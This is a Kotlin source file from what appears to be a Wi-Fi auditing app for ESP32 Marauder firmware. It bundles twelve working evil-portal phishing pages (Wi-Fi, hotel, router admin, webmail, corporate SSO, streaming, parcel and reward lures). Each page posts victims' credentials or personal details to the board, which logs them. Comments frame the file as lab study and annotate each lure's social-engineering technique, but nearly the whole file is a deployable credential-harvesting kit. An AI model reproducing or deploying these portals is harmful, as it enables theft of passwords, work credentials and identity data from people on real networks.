package com.hunt.core.marauder

/**
 * Captive-portal pages bundled into Hunt so the evil portal works with NO SD card: each is pushed to the board over
 * serial with `evilportal -c sethtmlstr <html>`, which needs the whole page on ONE line (no newlines) and small enough
 * for the firmware's byte buffer. Every page POSTs to `/get` with fields named `email` and `password`, which Marauder
 * captures and prints as `u: … p: …` — so even a page labelled "Room number / Surname" still logs through that pair.
 *
 * These are GENERIC ARCHETYPES for authorised lab study, not clones of any real brand: the point is to learn the
 * *shape* of each lure (what it asks for and why people fall for it), which is also why each carries a [Portal.note]
 * naming the social-engineering technique. For your own networks and devices only.
 */
object PortalTemplates {
    data class Portal(
        val id: String,
        val title: String,
        val html: String,
        /** The social-engineering technique this archetype demonstrates — shown in the picker and the learn card. */
        val note: String = "",
        /** What the form harvests, for the study notes. */
        val harvests: String = "email + password",
    )

    private const val STYLE = "font-family:system-ui,sans-serif;max-width:360px;margin:38px auto;padding:0 18px;color:#222"
    private const val FIELD = "width:100%;box-sizing:border-box;padding:12px;margin:7px 0;font-size:16px;border:1px solid #ccc;border-radius:7px"
    private const val BTN = "width:100%;padding:12px;font-size:16px;margin-top:10px;border:0;border-radius:7px;background:#1a73c0;color:#fff"
    private const val LOGO = "width:56px;height:56px;border-radius:14px;margin:0 auto 10px;display:flex;align-items:center;justify-content:center;font-size:28px"
    private const val FOOT = "color:#999;font-size:12px;margin-top:16px"

    /** One field: visible [label]/[placeholder], posted under [name] (email|password), input [type]. */
    private data class F(val name: String, val label: String, val type: String = "text")

    private fun page(
        title: String, badge: String, badgeBg: String, heading: String, sub: String,
        f1: F, f2: F?, btn: String, foot: String, terms: Boolean = false,
    ): String {
        val sb = StringBuilder("<!DOCTYPE html><html><head><meta charset=\"utf-8\">")
        sb.append("<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>").append(title).append("</title></head>")
        sb.append("<body style=\"").append(STYLE).append("\">")
        sb.append("<div style=\"").append(LOGO).append(";background:").append(badgeBg).append("\">").append(badge).append("</div>")
        sb.append("<h2 style=\"text-align:center;margin:4px 0\">").append(heading).append("</h2>")
        sb.append("<p style=\"text-align:center;color:#666;font-size:14px\">").append(sub).append("</p>")
        sb.append("<form method=\"POST\" action=\"/get\">")
        sb.append("<input name=\"").append(f1.name).append("\" type=\"").append(f1.type).append("\" placeholder=\"").append(f1.label).append("\" style=\"").append(FIELD).append("\" required>")
        if (f2 != null) sb.append("<input name=\"").append(f2.name).append("\" type=\"").append(f2.type).append("\" placeholder=\"").append(f2.label).append("\" style=\"").append(FIELD).append("\" required>")
        if (terms) sb.append("<label style=\"font-size:13px;color:#666;display:block;margin:6px 2px\"><input type=\"checkbox\" checked> I accept the terms of service</label>")
        sb.append("<button type=\"submit\" style=\"").append(BTN).append("\">").append(btn).append("</button></form>")
        sb.append("<p style=\"text-align:center;").append(FOOT).append("\">").append(foot).append("</p>")
        sb.append("</body></html>")
        return sb.toString()
    }

    private val EMAIL = F("email", "Email address", "email")
    private val PASS = F("password", "Password", "password")

    val all: List<Portal> = listOf(
        Portal("wifi", "Wi-Fi sign-in",
            page("Wi-Fi Login", "📶", "#1a73c0", "Connect to Wi-Fi", "Sign in with your email to get online.",
                EMAIL, PASS, "Connect", "Secure connection"),
            note = "Baseline captive portal. People expect a 'sign in to use this Wi-Fi' page, so a login form feels normal — that expectation is the whole attack.",
            harvests = "email + password"),

        Portal("terms", "Free Wi-Fi + terms",
            page("Free Wi-Fi", "🎁", "#2e9e5b", "Free Wi-Fi", "Enter your email and accept the terms to connect.",
                EMAIL, null, "Get online", "No password needed", terms = true),
            note = "Low-friction consent lure: asks for just an email + a pre-ticked 'accept terms' box. The small ask lowers suspicion; the email alone seeds later spear-phishing.",
            harvests = "email"),

        Portal("hotel", "Guest / hotel Wi-Fi",
            page("Guest Wi-Fi", "🏨", "#8a6d3b", "Guest Internet Access", "Enter your room number and surname to connect.",
                F("email", "Room number"), F("password", "Surname"), "Connect", "Complimentary for guests"),
            note = "Context lure: in a hotel, 'room number + surname' feels right and isn't a password — teaching that phishing harvests identifiers, not only credentials.",
            harvests = "room number + surname"),

        Portal("airport", "Airport / public Wi-Fi",
            page("Airport Wi-Fi", "✈", "#0d6efd", "Free Airport Wi-Fi", "60 minutes free. Enter your email to begin.",
                EMAIL, null, "Start browsing", "Sponsored connectivity"),
            note = "Scarcity + free-offer lure ('60 minutes free'). Travellers want quick internet and rarely scrutinise an airport portal.",
            harvests = "email"),

        Portal("router", "Router admin",
            page("Router Update", "🛠", "#b23", "Router firmware update", "Sign in as admin to finish a required update.",
                F("email", "Admin username"), PASS, "Update", "Gateway 192.168.1.1"),
            note = "Authority/urgency lure aimed at whoever manages the network: a 'required update' pushes admin credentials, which often unlock far more than the Wi-Fi.",
            harvests = "admin username + password"),

        Portal("webmail", "Webmail sign-in",
            page("Webmail", "✉", "#c0392b", "Sign in to Webmail", "Your session expired. Sign in to continue.",
                EMAIL, PASS, "Sign in", "Protect your account"),
            note = "Session-expiry lure. 'You've been signed out' is believable and routine, so re-entering email + password feels harmless.",
            harvests = "email + password"),

        Portal("sso", "Corporate SSO",
            page("Single Sign-On", "🔐", "#34506b", "Company Single Sign-On", "Use your work account to access resources.",
                F("email", "Work email"), PASS, "Sign in", "Authorised users only"),
            note = "Trust-the-logo corporate lure: an SSO page implies 'official IT'. Work credentials are the highest-value catch — the core of most real breaches.",
            harvests = "work email + password"),

        Portal("social", "Social login",
            page("Sign in", "👤", "#3b5998", "Sign in to continue", "Log in to continue to the service.",
                EMAIL, PASS, "Log in", "Keep me signed in"),
            note = "Generic 'log in to continue' wall. Password reuse means a social login often unlocks email and banking too — which is why reuse is the real vulnerability.",
            harvests = "email + password"),

        Portal("stream", "Streaming verify",
            page("Verify subscription", "🎬", "#111", "Verify your subscription", "Confirm your account to keep watching.",
                EMAIL, PASS, "Verify", "Billing secured"),
            note = "Account-verification + loss-aversion lure ('keep watching'). Fear of losing a paid service pushes people to 'confirm' credentials.",
            harvests = "email + password"),

        Portal("parcel", "Parcel redelivery",
            page("Redelivery", "📦", "#c47f17", "Schedule redelivery", "We missed you. Confirm details to redeliver.",
                EMAIL, F("password", "Postcode"), "Confirm", "Standard delivery"),
            note = "Everyday-expectation lure (the portal twin of a delivery smish). 'We missed you' creates urgency; email + postcode feed address/identity fraud.",
            harvests = "email + postcode"),

        Portal("reward", "Free-data reward",
            page("Claim reward", "🎉", "#7b2ff7", "Claim 5 GB free data", "Enter your number and email to claim.",
                F("email", "Mobile number"), F("password", "Email address", "email"), "Claim now", "Limited offer"),
            note = "Greed/reward lure with a fake limited offer. Pairs a phone number with an email — exactly what bulk SMS and email phishing campaigns want.",
            harvests = "mobile number + email"),

        Portal("secure", "Secure portal",
            page("Secure Access", "🛡", "#2e7d32", "Secure Wi-Fi access", "Verify your account to get online.",
                F("email", "Username"), PASS, "Verify", "Encrypted"),
            note = "Reassurance lure: words like 'secure', 'verify' and 'encrypted' borrow the language of safety to make handing over credentials feel responsible.",
            harvests = "username + password"),
    )

    val byId = all.associateBy { it.id }
    val default get() = all.first()
}
